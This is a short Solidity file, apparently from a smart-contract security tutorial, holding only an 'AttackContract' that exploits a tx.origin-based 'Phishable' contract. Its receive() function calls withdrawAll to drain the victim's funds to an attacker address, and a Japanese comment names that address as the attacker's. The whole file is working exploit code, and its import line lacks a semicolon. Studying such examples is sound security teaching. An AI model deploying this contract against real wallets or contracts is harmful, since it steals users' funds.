// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "./Phishable.sol"

contract AttackContract {

    Phishable phishableContract;
    address attacker; // 資金を受け取る攻撃者の住所

    constructor (Phishable _phishableContract, address _attackerAddress) {
        phishableContract = _phishableContract;
        attacker = _attackerAddress;
    }

    receive () external payable {
        phishableContract.withdrawAll(attacker);
    }
}